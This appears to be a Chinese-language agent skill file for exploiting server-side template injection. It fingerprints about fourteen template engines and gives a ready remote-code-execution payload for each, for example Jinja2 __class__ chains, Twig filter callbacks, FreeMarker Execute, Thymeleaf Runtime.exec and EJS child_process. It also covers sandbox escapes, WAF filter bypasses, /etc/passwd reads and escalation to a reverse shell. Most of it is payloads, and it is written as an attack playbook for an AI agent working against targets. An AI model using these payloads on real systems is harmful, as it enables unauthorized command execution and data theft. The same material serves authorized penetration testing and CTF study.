---
name: ssti-server-side-template-injection
description: |
  服务端模板注入（SSTI）方法学与引擎指纹决策树。覆盖探测三连（{{7*7}}/${7*7}/<%=7*7%> 反射判定）、
  14 引擎指纹区分（Jinja2/Twig/Smarty/Velocity/Thymeleaf/Freemarker/Handlebars/Moustache/Mako/ERB/Pebble/
  Groovy/Jade/Genshi）、每引擎 RCE 收口 payload、沙箱逃逸（Jinja2 __class__.__mro__ / Twig PEB / Smarty
  security policy bypass / Mako 缓存）。触发场景：目标用模板渲染用户输入、参数回显在 HTML、
  出现 {{ }} ${ } <%= %> *{ } 标记、Python Flask/Django/Jinja、PHP Twig/Smarty、Java Velocity/Thymeleaf/
  Freemarker、Node Jade/Pug/EJS、想从 SSTI 升 RCE、模板沙箱被绕、CTF 模板题时使用。
---

# SKILL: Server-Side Template Injection — 引擎指纹与 RCE

你处理的是"目标把用户输入作为模板表达式渲染，如何判定引擎、拿到 RCE 或文件读取"。

**核心原则**：先指纹判定引擎，再上该引擎的 RCE payload。不要盲目 `{{7*7}}` 后就冲 Jinja2 的 `__class__` 链——引擎错了一切都错。

---

## 0. QUICK START 探测三连

```text
{{7*7}}        → 反射 49 = 大括号族 (Jinja2/Twig/Smarty/Handlebars/Pebble)
${7*7}         → 反射 49 = 美元花括号族 (FreeMarker/Velocity/Thymeleaf/Mako/Spring EL)
<%=7*7%>       → 反射 49 = ERB/ASP/JSP 表达式族
#{7*7}         → 反射 49 = Ruby/Smarty
*{7*7}         → 反射 49 = Thymeleaf
```

**区分要点**（不是反射一个 49 就够）：
- `{{7*'7'}}` → Jinja2 回 `7777777`（字符串乘法）；Twig 回 `49`（Number*String 不支持）；Smarty 报错
- `${7*'7'}` → FreeMarker 报错；Velocity 回 `7777777`
- 这一发可以区分同族不同引擎

---

## 1. 引擎指纹决策树

```
探测三连 + 7*'7' 差异
├─ {{.*}} 族
│   ├─ {{7*'7'}} == "7777777"     → Jinja2 (Python)     → __class__ 链 RCE
│   ├─ {{7*'7'}} 报错/无            → Twig (PHP)          → _self RCE
│   ├─ {7*'7'} == "49"             → Smarty (PHP)        → {if} RCE
│   ├─ {{7*7}} 且 {{this}}         → Handlebars          → prototype/exploit
│   └─ {{7*'7'}} 无乘法             → Pebble (Java)       → 命令执行
│
├─ ${.*} 族
│   ├─ ${7*'7'} == "7777777"       → Velocity (Java)     → #set/$class RCE
│   ├─ ${7*'7'} 报错                → FreeMarker (Java)   → ?eval/exec RCE
│   ├─ ${7*7} 且 *{7*7}            → Thymeleaf (Java)    → Spring EL RCE
│   └─ ${7*7} Python 味             → Mako (Python)       → <%python> RCE
│
├─ <%=.*%> 族
│   ├─ Ruby ERB                    → <%=`id`%>
│   └─ ASP/JSP                    → 强 Java 栈
│
├─ #{.*} 族
│   ├─ Ruby                       → #{`id`}
│   └─ Smarty 备用
│
└─ 无上述反射 → 可能非 SSTI，或做了过滤（试编码绕过：{{ → \x7b\x7b，HTML 实体）
```

完整 14 引擎判定矩阵表 + 每引擎首恶 payload 在 [references/engine-fingerprint.md](references/engine-fingerprint.md)。

---

## 2. RCE 收口（每引擎一条）

### Jinja2 / Mako（Python）
```text
# Jinja2 沙箱逃逸，经典 __class__.__mro__ 链
{{''.__class__.__mro__[1].__subclasses__()[N](...)}}   # N = 找 <class 'os'> 的下标
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
{{cycler.__init__.__globals__.os.popen('id').read()}}

# Mako（直接跑 Python）
<%import os;os.system('id')%>
```

### Twig（PHP）
```text
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
{{['id']|filter('system')}}
```

### Smarty（PHP）
```text
{system('id')}
{if exec('id')}{/if}        # security policy 下用 {if}
{Smarty_Internal_Write_File::writeFile($name,$content,$mode)}
```

### FreeMarker（Java）
```text
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
${"freemarker.template.utility.Execute"?new()("id")}
[#assign...]  (方括号语法绕过 <# 过滤)
```

### Velocity（Java）
```text
#set($e="exp")#set($c=$e.class.forName("java.lang.Runtime"))
$#set($str=$c.getClass().forName("java.lang.String"))
##
$class.inspect("java.lang.Runtime").type.getRuntime().exec("id")
```

### Thymeleaf（Java Spring）
```text
__${T(java.lang.Runtime).getRuntime().exec("id")}__::.x
[[${T(java.lang.Runtime).getRuntime().exec('id')}]]
```
Thymeleaf SSTI 需要表达式在属性 `th:text="${...}"` 里；URL path 上 `__${...}__` 是预处理表达式。

### Pebble（Java）
```text
{% set cmd = 'id' %}
{% set bytes = (cmd).execute() %}{{bytes}}
```

### ERB（Ruby）
```text
<%= `id` %>
<%= system('id') %>
<%= IO.popen('id').read %>
```

### Handlebars / Jade-Pug / EJS（Node）
```text
# Handlebars prototype gadget (需应用有 merge 漏洞配合，见 prototype-pollution)
{{#with "s" as |string|}}{{#with "e"}}{{#with split as |conslist|}}{{this.pop}}{{this.push "lookup"}}{{#with split as |conslist|}}{{this.pop}}{{this.push "require"}}{{this.pop}}{{#each conslist}}{{#with (string.sub this 0)}}{{#with .}}...{{this (conslist 0) (conslist 1)}}{{/with}}{{/with}}{{/each}}{{/with}}{{/with}}{{/with}}{{/with}}

# EJS（有 opts 闭包时）
<%= global.process.mainModule.require('child_process').execSync('id') %>

# Pug/Jade
#{global.process.mainModule.require('child_process').execSync('id')}
```

---

## 3. 沙箱逃逸要点

完整逃逸技巧在 [references/sandbox-escape.md](references/sandbox-escape.md)。关键：

- **Jinja2**：沙箱禁了 `__builtins__`/`__globals__` 直取时，转 `__class__.__mro__[N].__subclasses__()` 枚举所有可加载类（找 `os`/`subprocess.Popen`/`socket._socketobject`），或 `cycler`/`joiner`/`namespace` 这些内置对象还有 `__globals__` 残留。
- **Twig**：沙箱禁函数时 `_self.env` 反射 `registerUndefinedFilterCallback` 再 `getFilter` 调任意函数。
- **Smarty**：`security_policy` 禁 `{php}` 后改 `{if}`（Expression 内可调函数）。
- **FreeMarker**：禁 `?new` 时用 `?api`（`object?api.class`）或方括号语法 `[#assign]` 绕标签过滤。

---

## 4. 升级路径

```
反射确认 SSTI ?
├─ 文件读取（Jinja2 {{''.__class__...open('/etc/passwd').read()}} / Freemarker 读 classpath）
│   → Level 3 敏感数据
├─ RCE（见上每引擎）
│   → Level 1 RCE；reverse-shell 或直接命令
└─ 沙箱拦 → 升级 sandbox-escape reference
```

---

## 必须避免的坑

1. **不要盲上 Java 引擎 payload 打 Python** — Jinja2 的 `__class__` 链对 Twig/Smarty 无效，反之亦然。
2. **`{{7*7}}` 反射不等于一定能 RCE** — 一些引擎开了沙箱或禁执行，反射仅说明渲染，还要测 RCE 链。
3. **Java 模板引擎常与 SpringEL 混淆** — Thymeleaf 的 `${}` 里其实是 SpEL，`T(java.lang.Runtime)` 是 SpEL 语法不是 Thymeleaf 自身。
4. **CTF 经常加 WAF 过滤 `{{` `}}`** — 用 Unicode `\x7b\x7b`、HTML 实体 `&#123;&#123;`、`{%set%}` 变体绕。
5. **Pebble/Groovy 这类较少见但 Java 栈常见** — 指纹错失会误判。
6. **反序列化与 SSTI 区分** — 人民常把 Fastjson JNDI 当 SpEL，看 sink：`logger.info(${user})` 多为 SSTI/SpEL；`JSON.parse(user)` 多为反序列化。

## Reference 文件使用指南

| 场景 | 读取文件 | 触发条件 |
|---|---|---|
| 14 引擎完整判定矩阵 + 每引擎首恶 payload | `references/engine-fingerprint.md` | 已确认 SSTI 但不确定是哪个引擎；或某引擎 payload 失效要换 |
| Jinja2/Twig/Smarty/FreeMarker 沙箱逃逸技巧 | `references/sandbox-escape.md` | 引擎开了沙箱，基础 RCE payload 被拦 |
| 本地 PAT 语料 SSTI 完整 payload | `../payloads-all-the-things/references/Server Side Template Injection/README.md` | 需要某引擎更全 payload 变体 |

## 与其他 skill 的关系

- Java 栈（Spring/Thymeleaf/FreeMarker/Velocity）整体 → `known-product-exploit`
- 反序列化（Fastjson/JNDI）与 SSTI 易混 → `deserialization-exploit`
- 拿 RCE 后 → `remote-cmd-execution`、`php-payload-builder`
- Java 方法学（含 SpEL）→ `pentest-playbook/references/java-deserialization.md`
- 全方法学路由 → `pentest-playbook`
